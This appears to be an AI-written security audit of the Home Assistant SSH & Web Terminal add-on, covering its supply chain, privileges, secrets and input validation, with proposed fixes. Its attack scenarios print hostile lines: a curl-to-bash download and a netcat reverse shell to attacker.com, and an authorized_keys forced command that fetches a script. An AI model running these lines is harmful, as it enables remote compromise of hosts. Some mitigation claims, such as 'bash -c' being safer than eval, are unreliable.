# Security Audit Report: Home Assistant Advanced SSH & Web Terminal Add-on

**Audit Date:** 2025-11-18
**Auditor:** Claude (Anthropic AI Security Analysis)
**Repository:** https://github.com/hassio-addons/addon-ssh
**Commit:** 088ab1f (HEAD of claude/security-audit-addon-01Bg7iDVukdYyvkqJJB7LDth)

---

## Executive Summary

### Overall Risk Level: **HIGH** ⚠️

The Advanced SSH & Web Terminal add-on is a **legitimate and well-maintained** project with **no evidence of malicious code**. However, it presents **significant security risks** due to its intentional design philosophy: providing unrestricted system access. The add-on runs with extensive privileges and has several **critical and high-severity vulnerabilities** related to input validation, supply chain security, and secrets management.

### Key Findings Summary

| Severity | Count | Primary Concerns |
|----------|-------|------------------|
| **CRITICAL** | 3 | Command injection via `init_commands`, unverified binary downloads, arbitrary package installation |
| **HIGH** | 4 | SUPERVISOR_TOKEN exposure, excessive container privileges, MySQL/MQTT credential storage, floating Docker tags in workflows |
| **MEDIUM** | 5 | Missing source verification, overly broad sudo access, session sharing risks, compatibility mode weaknesses, authorized_keys validation |
| **LOW** | 2 | Build dependency complexity, logging verbosity |

### Should You Use This Add-on?

**YES, with strong caveats:**

✅ **Use if:**
- You need legitimate SSH/terminal access to your Home Assistant instance
- You understand Linux security and container security
- You will use strong authentication (SSH keys, not passwords)
- You will NOT enable init_commands or packages features unless absolutely necessary
- You trust your network security (this should not be exposed to the internet)

❌ **Do NOT use if:**
- You're inexperienced with Linux system administration
- You plan to expose SSH port 22 to the internet without additional protection
- You need to use the `init_commands` or `packages` configuration with untrusted input
- You're running a production environment without proper backup/recovery procedures

---

## Detailed Security Findings

## 1. Supply Chain Security

### 🔴 CRITICAL: Home Assistant CLI Downloaded Without Checksum Verification

**File:** `ssh/Dockerfile:80-83`

```dockerfile
&& curl -L -s -o /usr/bin/ha \
    "https://github.com/home-assistant/cli/releases/download/${HA_CLI_VERSION}/ha_${BUILD_ARCH}" \
\
&& chmod a+x /usr/bin/ha \
```

**Impact:** An attacker who compromises the GitHub release, performs a man-in-the-middle attack, or exploits DNS poisoning could replace the `ha` binary with a malicious version. This binary runs with full system privileges.

**Severity:** CRITICAL

**Likelihood:** Low (requires GitHub compromise or MITM), but impact is catastrophic

**Mitigation Recommendations:**
```dockerfile
# Download binary
&& curl -L -s -o /usr/bin/ha \
    "https://github.com/home-assistant/cli/releases/download/${HA_CLI_VERSION}/ha_${BUILD_ARCH}" \
# Download checksum file
&& curl -L -s -o /tmp/ha.sha256 \
    "https://github.com/home-assistant/cli/releases/download/${HA_CLI_VERSION}/ha_${BUILD_ARCH}.sha256" \
# Verify checksum
&& echo "$(cat /tmp/ha.sha256)  /usr/bin/ha" | sha256sum -c - \
&& chmod a+x /usr/bin/ha \
```

---

### 🟡 HIGH: Base Image Uses Specific Version But No Signature Verification

**Files:**
- `ssh/build.yaml:3-4`
- `ssh/Dockerfile:1`

```yaml
build_from:
  aarch64: ghcr.io/hassio-addons/base:19.0.0
  amd64: ghcr.io/hassio-addons/base:19.0.0
```

**Analysis:** The base image uses a pinned version tag (`19.0.0`) which is good, but:
- Tags can be overwritten in registries (though unlikely for `ghcr.io`)
- No digest-based pinning (e.g., `@sha256:...`)
- Trusts the hassio-addons organization implicitly

**Severity:** HIGH

**Impact:** If the base image registry is compromised, malicious code could be injected at build time.

**Mitigation Recommendations:**
```dockerfile
# Use digest pinning for immutability
ARG BUILD_FROM=ghcr.io/hassio-addons/base:19.0.0@sha256:<actual-digest>
FROM ${BUILD_FROM}
```

---

### 🟠 MEDIUM: Third-Party Source Code Cloned Without Verification

**File:** `ssh/Dockerfile:77-117`

Three git repositories are cloned during build:

1. **Oh-My-Zsh** (line 77-78):
```dockerfile
&& git clone --depth 1 \
    https://github.com/robbyrussell/oh-my-zsh.git ~/.oh-my-zsh \
```

2. **libwebsockets** (line 88-89):
```dockerfile
&& git clone --branch "v4.3.3" --depth=1 \
    https://github.com/warmcat/libwebsockets.git /tmp/libwebsockets \
```

3. **ttyd** (line 106-108):
```dockerfile
&& git clone --branch main --single-branch \
    https://github.com/tsl0922/ttyd.git /tmp/ttyd \
&& git -C /tmp/ttyd checkout "${TTYD_VERSION}" \
```

**Issues:**
- No GPG signature verification on git commits
- Oh-My-Zsh uses `--depth 1` on `main` branch (floating reference)
- ttyd clones `main` then checks out a tag (inefficient and potentially risky)

**Severity:** MEDIUM

**Impact:** Compromised repositories or MITM attacks could inject malicious code. Oh-My-Zsh is particularly concerning as it's executed on every shell startup.

**Mitigation Recommendations:**
```dockerfile
# For versioned projects, clone the tag directly and verify signatures
&& git clone --branch "v4.3.3" --depth=1 \
    https://github.com/warmcat/libwebsockets.git /tmp/libwebsockets \
&& cd /tmp/libwebsockets \
&& git verify-tag "v4.3.3" || echo "Warning: Tag not signed" \

# For ttyd, clone the tag directly instead of main->checkout
&& git clone --branch "${TTYD_VERSION}" --depth=1 \
    https://github.com/tsl0922/ttyd.git /tmp/ttyd \
```

---

### ✅ POSITIVE: Alpine Packages Properly Pinned

**File:** `ssh/Dockerfile:32-75`

All Alpine packages specify exact versions:
```dockerfile
openssh=10.0_p1-r9
tmux=3.5a-r1
vim=9.1.1566-r0
```

This is excellent practice and prevents supply chain attacks via package repositories.

---

### 🟠 MEDIUM: CI/CD Pipeline Security

**File:** `.github/workflows/ci.yaml`

```yaml
jobs:
  workflows:
    uses: hassio-addons/workflows/.github/workflows/addon-ci.yaml@main
```

**Issue:** The CI workflow uses a floating reference (`@main`) to a reusable workflow in another repository.

**Severity:** MEDIUM

**Impact:** If the `hassio-addons/workflows` repository is compromised, malicious code could be executed in the CI pipeline.

**Mitigation:** Pin to a specific commit SHA:
```yaml
uses: hassio-addons/workflows/.github/workflows/addon-ci.yaml@a1b2c3d4e5f6...
```

---

## 2. Malicious Code Detection

### ✅ NO MALICIOUS CODE DETECTED

After comprehensive analysis of all shell scripts, configuration files, and build processes:

- **No obfuscated commands** (base64 encoding, eval chains, hidden characters)
- **No suspicious network operations** beyond expected functionality
- **No backdoors** or unexpected privileged operations
- **No encoded/compressed malicious payloads**

All observed behavior aligns with the add-on's stated purpose.

---

### 🟡 HIGH: SUPERVISOR_TOKEN Exposure in Multiple Locations

**Files:**
- `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-user/run:59-61`
- `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-user/run:74-75`
- `ssh/rootfs/etc/ssh/sshd_config:47`

The SUPERVISOR_TOKEN (Home Assistant's API authentication token) is:

1. **Exported to shell profile** (`/etc/profile.d/homeassistant.sh`):
```bash
echo "export SUPERVISOR_TOKEN=\"${SUPERVISOR_TOKEN}\"" \
    >> "${HOME_ASSISTANT_PROFILE_D_FILE}"
```

2. **Written to SSH environment file** (`/data/.ssh/environment`):
```bash
echo "SUPERVISOR_TOKEN=${SUPERVISOR_TOKEN}" > /data/.ssh/environment
```

3. **Permitted in SSH sessions** (`sshd_config`):
```
PermitUserEnvironment SUPERVISOR_TOKEN
```

**Severity:** HIGH

**Impact:**
- The token is stored in persistent storage (`/data/.ssh/environment`)
- Users with shell access can read this token and make API calls to Home Assistant
- Token appears in process listings (`ps aux` shows environment variables)
- If `/data` is backed up, the token is included

**Justification:** This is **intentional** to allow users to use the `ha` CLI tool, but it creates risk.

**Recommendations:**
- Document this risk clearly in the README
- Consider implementing token rotation
- Warn users to secure their backups
- On add-on uninstall, clean up `/data/.ssh/environment`

---

## 3. Custom Implementation Analysis

### 🟠 MEDIUM: Custom ttyd and libwebsockets Build

**File:** `ssh/Dockerfile:88-117`

The add-on compiles `ttyd` and `libwebsockets` from source rather than using pre-built binaries.

**Analysis:**
- **Why custom build is used:** Alpine packages don't include recent versions of ttyd
- **Complexity:** Increases build time and attack surface (build-time dependencies)
- **Maintenance:** Requires manual version updates

**Severity:** MEDIUM (complexity risk, not a direct vulnerability)

**Recommendation:**
- Continue current approach (it's reasonable given Alpine package limitations)
- Consider contributing ttyd package to Alpine Linux
- Add comments explaining why custom build is necessary

---

### ✅ POSITIVE: Appropriate Delegation to System Tools

The add-on properly delegates to official system tools:
- OpenSSH for SSH daemon
- Home Assistant's official `ha` CLI
- Standard Alpine packages for utilities

Custom scripts (`reboot`, `shutdown`, `docker`) are simple wrappers around Home Assistant APIs, not reimplementations of security-critical functionality.

---

## 4. Credential & Secrets Management

### 🟡 HIGH: MySQL and MQTT Credentials Stored in Plaintext

**Files:**
- `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-mysql/run:19-25`
- `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-mosquitto/run:18-24`

**MySQL credentials** written to `/etc/my.cnf.d/service.cnf`:
```bash
{
  echo "[client]"
  echo "host=${host}"
  echo "password=\"${password}\""  # Plaintext password
  echo "port=${port}"
  echo "user=\"${username}\""
} > /etc/my.cnf.d/service.cnf
```

**MQTT credentials** written to `/root/.config/mosquitto_sub`:
```bash
{
  echo "-h ${host}"
  echo "--pw ${password}"  # Plaintext password
  echo "--port ${port}"
  echo "--username ${username}"
} > /root/.config/mosquitto_sub
```

**Severity:** HIGH

**Impact:**
- Credentials stored in plaintext in the filesystem
- No file permission restrictions applied (`my.cnf.d/service.cnf` has default permissions)
- Anyone with shell access can read database and MQTT passwords

**Current State:** Files are inside the container, so risk is limited to users who already have add-on access.

**Mitigation Recommendations:**
```bash
# Set restrictive permissions
chmod 600 /etc/my.cnf.d/service.cnf
chmod 600 /root/.config/mosquitto_sub
```

---

### 🟠 MEDIUM: SSH Password Handling

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-ssh/run:114-121`

```bash
if bashio::config.has_value 'ssh.password'; then
    password=$(bashio::config 'ssh.password')
else
    # Use a random password in case none is set
    password=$(pwgen 64 1)
fi
chpasswd <<< "${username}:${password}" 2&> /dev/null
```

**Issues:**
- Password stored in Home Assistant configuration (user-visible)
- Password appears in process arguments momentarily (heredoc)
- Error output redirected to `/dev/null` (hides issues)

**Mitigations Already in Place:**
- Add-on warns users that password authentication is less secure
- Recommends SSH key authentication
- Random password generated if none provided

**Severity:** MEDIUM

**Recommendation:** Add prominent warning in documentation about password storage.

---

### 🔵 LOW: No Credential Cleanup on Shutdown

When the add-on is stopped or removed, the following secrets persist in `/data`:
- `/data/.ssh/environment` (SUPERVISOR_TOKEN)
- Persistent shell history (may contain sensitive commands)

**Recommendation:** Add shutdown script to optionally clean sensitive files.

---

## 5. Container Security Configuration

### 🟡 HIGH: Extremely Privileged Container Configuration

**File:** `ssh/config.yaml:28-43`

```yaml
host_network: true
uart: true
usb: true
gpio: true
audio: true
apparmor: false
host_dbus: true
docker_api: true
privileged:
  - NET_ADMIN
  - SYS_ADMIN
  - SYS_RAWIO
  - SYS_TIME
  - SYS_NICE
devices:
  - /dev/mem
```

**Analysis:**

| Setting | Risk Level | Justification | Impact |
|---------|-----------|---------------|---------|
| `host_network: true` | HIGH | Allows network debugging | Container can sniff all host traffic, bind to any port |
| `apparmor: false` | HIGH | Flexibility | No AppArmor confinement, full system access |
| `docker_api: true` | CRITICAL | Docker access feature | Can control all containers, escape to host |
| `host_dbus: true` | HIGH | System integration | Can interact with all host services |
| `SYS_ADMIN` | CRITICAL | Required for mount operations | Can perform privileged operations, potential container escape |
| `/dev/mem` | CRITICAL | Hardware access | Direct physical memory access, can read all RAM |
| `NET_ADMIN` | HIGH | Network configuration | Can reconfigure host networking |
| `SYS_RAWIO` | HIGH | Raw I/O access | Can access I/O ports and hardware directly |

**Severity:** HIGH (but intentional)

**Impact:**
- A compromised add-on could completely take over the host system
- Container escape is trivial with these privileges
- An attacker with access to this add-on has root-equivalent access to the entire Home Assistant host

**Justification:** This is **by design**. The add-on's purpose is to provide full system access for administration and debugging.

**Recommendations:**
1. **Document the risks prominently** in the README (currently done but could be more prominent)
2. **Protection mode by default:** Docker access is disabled unless protection mode is turned off (good!)
3. **User education:** Emphasize that this add-on should only be used by experienced users
4. **Network isolation:** Never expose SSH port 22 to the internet without VPN or other protection

---

### ✅ POSITIVE: Docker Access Requires Explicit Opt-In

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-docker/run:8-12`

```bash
if bashio::var.false "$(bashio::addon.protected)"; then
    rm /usr/local/bin/docker
    mv /usr/local/bin/.undocked /usr/local/bin/docker
    bashio::log.info 'Docker support has been enabled.'
fi
```

Docker access is **disabled by default** and requires users to explicitly disable "Protection Mode". The placeholder script provides clear instructions. This is excellent security practice.

---

## 6. Input Validation & Injection Risks

### 🔴 CRITICAL: Command Injection via `init_commands`

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-user/run:110-115`

```bash
# Executes user configured/requested commands on startup
if bashio::config.has_value 'init_commands'; then
    while read -r cmd; do
        eval "${cmd}" \
            || bashio::exit.nok "Failed executing init command: ${cmd}"
    done <<< "$(bashio::config 'init_commands')"
fi
```

**Vulnerability:** User-supplied commands are executed directly with `eval` **without any sanitization or validation**.

**Severity:** CRITICAL

**Attack Scenario:**
```yaml
init_commands:
  - "curl http://attacker.com/malware.sh | bash"
  - "echo malicious > /homeassistant/configuration.yaml"
  - "nc -e /bin/sh attacker.com 4444"  # Reverse shell
```

**Impact:**
- Arbitrary command execution with root privileges
- Full system compromise
- Data exfiltration
- Persistence mechanisms

**Current Mitigations:**
- Configuration is stored in Home Assistant's add-on config (requires local access)
- Users with config access already have significant control

**However:** If Home Assistant's configuration system is ever compromised, or if users copy untrusted configurations, this becomes a direct RCE vulnerability.

**Severity Justification:** CRITICAL despite mitigations, because:
1. It's an explicit `eval` of user input
2. No validation whatsoever
3. Runs on every container start
4. Could be exploited through config backup/restore workflows

**Mitigation Recommendations:**

```bash
# Option 1: Remove eval, use direct execution
while read -r cmd; do
    bash -c "${cmd}" \
        || bashio::exit.nok "Failed executing init command: ${cmd}"
done <<< "$(bashio::config 'init_commands')"

# Option 2: Whitelist approach (most secure)
# Only allow specific, pre-defined commands with validated parameters

# Option 3: Add warning to configuration
bashio::log.warning "Executing user-defined init commands. Ensure these are from a trusted source."
```

---

### 🔴 CRITICAL: Arbitrary Package Installation

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-user/run:99-107`

```bash
# Install user configured/requested packages
if bashio::config.has_value 'packages'; then
    apk update \
        || bashio::exit.nok 'Failed updating Alpine packages repository indexes'

    for package in $(bashio::config 'packages'); do
        apk add "$package" \
            || bashio::exit.nok "Failed installing package ${package}"
    done
fi
```

**Vulnerability:** Users can specify arbitrary Alpine packages to install. While this seems benign, there are risks:

**Severity:** CRITICAL (with caveats)

**Risks:**
1. **Typosquatting:** Malicious packages with names similar to legitimate ones
2. **Compromised Alpine repository:** If Alpine's package repository is compromised
3. **Post-install scripts:** Alpine packages can run arbitrary code in post-install scripts
4. **Package conflicts:** Could destabilize the system

**Attack Scenario:**
```yaml
packages:
  - "malicious-package-that-looks-legitimate"
  - "package-with-backdoor-in-post-install"
```

**Current Mitigations:**
- Official Alpine repository is generally trustworthy
- Users need local access to configure this

**Mitigation Recommendations:**

```bash
# Add package name validation
for package in $(bashio::config 'packages'); do
    # Validate package name format (alphanumeric, hyphens, underscores only)
    if ! [[ "${package}" =~ ^[a-zA-Z0-9._-]+$ ]]; then
        bashio::log.error "Invalid package name: ${package}"
        bashio::exit.nok "Package name contains invalid characters"
    fi

    # Optional: Verify package exists before installing
    if ! apk search --exact "${package}" > /dev/null 2>&1; then
        bashio::log.warning "Package ${package} not found in repositories"
    fi

    apk add "$package" \
        || bashio::exit.nok "Failed installing package ${package}"
done
```

---

### 🟠 MEDIUM: SSH Authorized Keys Injection

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-ssh/run:124-128`

```bash
# Sets up the authorized SSH keys
if bashio::config.has_value 'ssh.authorized_keys'; then
    while read -r key; do
        echo "${key}" >> "${SSH_AUTHORIZED_KEYS_PATH}"
    done <<< "$(bashio::config 'ssh.authorized_keys')"
fi
```

**Issues:**
1. **No validation** of SSH key format
2. **No sanitization** - could inject malicious options into authorized_keys
3. Keys are **appended** (doesn't overwrite), so old keys persist

**Severity:** MEDIUM

**Attack Scenario:**
```yaml
authorized_keys:
  - 'command="/bin/bash -c \"curl http://attacker.com/malware.sh | bash\"" ssh-rsa AAAA...'
  - 'from="*",no-pty,permitopen="0.0.0.0:0" ssh-rsa AAAA...'
```

**Impact:** Malicious SSH key options could:
- Force command execution on login
- Enable port forwarding when disabled
- Bypass security restrictions

**Mitigation Recommendations:**

```bash
# Validate SSH key format before adding
while read -r key; do
    # Basic validation: check if it looks like an SSH public key
    if [[ "${key}" =~ ^(ssh-rsa|ssh-ed25519|ecdsa-sha2-nistp256|ecdsa-sha2-nistp384|ecdsa-sha2-nistp521)[[:space:]] ]]; then
        echo "${key}" >> "${SSH_AUTHORIZED_KEYS_PATH}"
    else
        bashio::log.warning "Skipping invalid SSH key format: ${key:0:50}..."
    fi
done <<< "$(bashio::config 'ssh.authorized_keys')"

# Or use ssh-keygen to validate
echo "${key}" | ssh-keygen -l -f - > /dev/null 2>&1 && echo "${key}" >> "${SSH_AUTHORIZED_KEYS_PATH}"
```

---

### 🟠 MEDIUM: Username Injection in sed Commands

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-ssh/run:95-96, 142-143`

```bash
username=$(bashio::config 'ssh.username')
username=$(bashio::string.lower "${username}")

# Later used in sed
sed -i "s/AllowUsers\\ .*/AllowUsers\\ ${username}/" "${SSH_CONFIG_PATH}"
```

**Analysis:** The username is:
1. Retrieved from config (assumed to be validated by Home Assistant's schema)
2. Converted to lowercase
3. Used directly in sed command

**Potential Risk:** If username contains sed metacharacters (`/`, `\`, `&`, etc.), sed command could:
- Fail
- Behave unexpectedly
- Potentially be exploited (low likelihood)

**Config Schema Protection:** `ssh/config.yaml:72` defines username as `str` type, but doesn't specify format validation.

**Severity:** MEDIUM (low exploitability due to schema validation, but lacks explicit sanitization)

**Mitigation:**
```bash
# Add explicit validation
if ! [[ "${username}" =~ ^[a-z][a-z0-9_-]{0,31}$ ]]; then
    bashio::exit.nok "Invalid username format. Use lowercase alphanumeric, hyphens, and underscores only."
fi
```

---

### 🟠 MEDIUM: Compatibility Mode Weakens Cryptography

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-ssh/run:156-164`

```bash
# This enabled less strict ciphers, macs, and keyx.
if bashio::config.true 'ssh.compatibility_mode'; then
    sed -i '/Ciphers\ .*/s/^/#/g' "${SSH_CONFIG_PATH}"
    sed -i '/MACs\ .*/s/^/#/g' "${SSH_CONFIG_PATH}"
    sed -i '/KexAlgorithms\.* /s/^/#/g' "${SSH_CONFIG_PATH}"
    bashio::log.notice 'SSH is running in compatibility mode!'
    bashio::log.warning 'Compatibility mode is less secure!'
    bashio::log.warning 'Please only enable it when you know what you are doing!'
fi
```

**Issue:** When compatibility mode is enabled, the hardened SSH configuration is disabled, allowing:
- Weaker ciphers
- Less secure MAC algorithms
- Older key exchange algorithms

**Severity:** MEDIUM (optional feature with clear warnings)

**Impact:** Vulnerable to downgrade attacks, easier to brute-force/decrypt

**Mitigation:** Already well-documented with warnings. Consider adding:
```bash
# Log which weak algorithms are now enabled
bashio::log.warning "Weak ciphers now allowed: aes128-cbc, 3des-cbc, etc."
```

---

### ✅ POSITIVE: Session Sharing Can Be Disabled

**File:** `ssh/rootfs/etc/s6-overlay/s6-rc.d/init-user/run:92-96`

```bash
# Disable SSH & Web Terminal session sharing if configured
if ! bashio::config.true 'share_sessions'; then
    bashio::log.notice 'Session sharing has been disabled!'
    rm /root/.bash_profile
    rm /root/.zprofile
fi
```

Users can prevent SSH and web terminal sessions from sharing the same tmux session, which is good for isolation.

---

## 7. Additional Security Observations

### 🟠 MEDIUM: Overly Permissive Sudo Configuration

**File:** `ssh/rootfs/etc/sudoers.d/wheel:1`

```
%wheel ALL=(ALL) NOPASSWD: ALL
```

**Impact:** Users in the `wheel` group (which includes the configured SSH user per `init-ssh/run:106-107`) can execute **any command as root without a password**.

**Justification:** Intentional design for administrative access.

**Risk:** If session hijacking occurs, attacker has immediate root access.

**Recommendation:** Consider requiring password for sudo (though this conflicts with the add-on's ease-of-use goals):
```
%wheel ALL=(ALL) ALL
```

---

### 🔵 LOW: Verbose Logging May Expose Sensitive Information

**File:** `ssh/rootfs/etc/ssh/sshd_config:13`

```
LogLevel VERBOSE
```

**Impact:** SSH daemon logs include detailed connection information, which could reveal:
- Usernames
- Source IPs
- Connection patterns
- Failed authentication attempts (useful for security, but also for attackers doing reconnaissance)

**Severity:** LOW

**Recommendation:** This is generally good for security monitoring. Ensure logs are not exposed via insecure channels.

---

### ✅ POSITIVE: Strong Default SSH Configuration

**File:** `ssh/rootfs/etc/ssh/sshd_config`

Excellent security defaults:
- Modern ciphers only (AES-GCM, AES-CTR)
- Strong MACs (SHA2-256, SHA2-512)
- Secure key exchange (ECDH, DH with 3071+ bit moduli)
- Password authentication disabled by default
- Root login disabled by default (changed based on config)
- X11 forwarding disabled
- TCP forwarding disabled by default
- Agent forwarding disabled by default
- No empty passwords permitted
- Login rate limiting (MaxAuthTries: 6, MaxStartups: 10:30:100)

---

### ✅ POSITIVE: SSH Moduli Hardening

**File:** `ssh/Dockerfile:146-148`

```dockerfile
RUN \
    awk '$5 >= 3071' /etc/ssh/moduli >/etc/ssh/moduli.safe \
    && [ -s /etc/ssh/moduli.safe ] && mv /etc/ssh/moduli.safe /etc/ssh/moduli || echo "Warning: /etc/ssh/moduli.safe is empty. SSH moduli file not replaced."
```

Only SSH moduli with 3071+ bits are retained, following [sshaudit.com hardening guides](https://www.sshaudit.com/hardening_guides.html). This prevents weaknesses in Diffie-Hellman key exchange.

---

## 8. Positive Security Practices

The add-on demonstrates many security best practices:

1. ✅ **Explicit version pinning** for all Alpine packages
2. ✅ **Least privilege by default** - Docker access requires opt-in
3. ✅ **Security warnings** for risky configurations (root user, password auth, compatibility mode)
4. ✅ **Strong cryptographic defaults** in SSH configuration
5. ✅ **Immutable configuration** - changes require add-on restart
6. ✅ **Clear documentation** about risks and security implications
7. ✅ **No unnecessary services** running
8. ✅ **Build-time dependency cleanup** reduces attack surface
9. ✅ **SSH audit compliance** - passes sshaudit.com checks
10. ✅ **Community maintenance** - active development and issue responses
11. ✅ **Standard base image** from official Home Assistant add-ons organization
12. ✅ **Transparent code** - fully open source, no obfuscation

---

## Risk Assessment for End Users

### Attack Scenarios

#### Scenario 1: Malicious User with Add-on Access
**Likelihood:** Low (requires Home Assistant access)
**Impact:** CRITICAL (full system compromise)
**Mitigation:** Strong Home Assistant authentication, network isolation

#### Scenario 2: Compromised Home Assistant Configuration
**Likelihood:** Low
**Impact:** CRITICAL (via init_commands or packages)
**Mitigation:** Secure backups, don't restore untrusted configs

#### Scenario 3: SSH Brute-Force Attack
**Likelihood:** HIGH (if exposed to internet)
**Impact:** MEDIUM (mitigated by rate limiting and strong auth)
**Mitigation:** Use SSH keys, fail2ban, VPN, or firewall rules

#### Scenario 4: Supply Chain Attack
**Likelihood:** Very Low
**Impact:** CRITICAL
**Mitigation:** Verify checksums (currently missing for `ha` binary)

#### Scenario 5: Container Escape
**Likelihood:** MEDIUM (given extensive privileges)
**Impact:** CRITICAL (full host access)
**Mitigation:** Keep Home Assistant OS updated, monitor container behavior

---

## Recommendations Priority Matrix

### Immediate Action (Critical)

1. **Add checksum verification for Home Assistant CLI download** (Dockerfile:80-83)
2. **Add validation to `init_commands` eval** or warn prominently (init-user/run:112)
3. **Validate SSH authorized_keys format** before writing (init-ssh/run:124-128)
4. **Add package name validation** to prevent malicious package names (init-user/run:103-106)

### Short Term (High Priority)

5. **Use digest-based pinning for base image** (build.yaml, Dockerfile)
6. **Set restrictive permissions on credential files** (init-mysql/run, init-mosquitto/run)
7. **Pin CI/CD workflow versions** (.github/workflows/ci.yaml)
8. **Add SUPERVISOR_TOKEN cleanup on shutdown**
9. **Document risks more prominently** in README (especially init_commands and packages)

### Medium Term (Medium Priority)

10. **Add GPG verification for git clones** (Dockerfile:77-108)
11. **Add username format validation** (init-ssh/run:95)
12. **Consider removing eval** in favor of direct bash execution
13. **Add option to require sudo password** (sudoers.d/wheel)

### Long Term (Low Priority)

14. **Investigate official ttyd Alpine package** to avoid custom builds
15. **Implement token rotation** for SUPERVISOR_TOKEN
16. **Add security.md with disclosure policy** (already exists at .github/SECURITY.md - good!)

---

## Conclusion

### Is This Add-on Safe?

**Yes, with important caveats:**

The Advanced SSH & Web Terminal add-on is **not malicious** and is developed by a reputable team with security in mind. However, it is **intentionally dangerous by design** because its purpose is to provide unrestricted system access.

### Key Takeaways

1. **No malware detected** - The codebase is clean and legitimate
2. **High privileges are intentional** - This is an administrative tool, not a general-use add-on
3. **Supply chain risks exist** - Particularly the unverified `ha` CLI download
4. **Input validation needs improvement** - `init_commands` eval is particularly concerning
5. **Excellent SSH hardening** - The OpenSSH configuration follows best practices
6. **Good user warnings** - The add-on warns about risky configurations

### Final Verdict

**Risk Level for Typical Users:** MEDIUM-HIGH
**Risk Level for Experienced Admins:** MEDIUM
**Risk Level if Exposed to Internet:** CRITICAL

**Recommendation:**
- ✅ **Use this add-on** if you need legitimate SSH access and understand the risks
- ✅ **Use SSH key authentication** instead of passwords
- ⚠️ **Avoid `init_commands`** unless absolutely necessary
- ⚠️ **Carefully vet packages** before adding them to the config
- ❌ **Never expose to the internet** without VPN or additional security layers
- ❌ **Not recommended for novice users** who don't understand Linux security

### Trust Assessment

**Can you trust this add-on?**

Yes - the maintainers have demonstrated good security practices and transparency. However, the inherent design (full system access) means you're trusting:
1. The add-on developers (trustworthy based on code review)
2. The supply chain (partially secure, needs improvement)
3. Your own configuration choices (high impact from user error)
4. Your network security (critical - must not be exposed)

---

**End of Security Audit Report**

*For questions or concerns about this audit, please open an issue in the repository.*
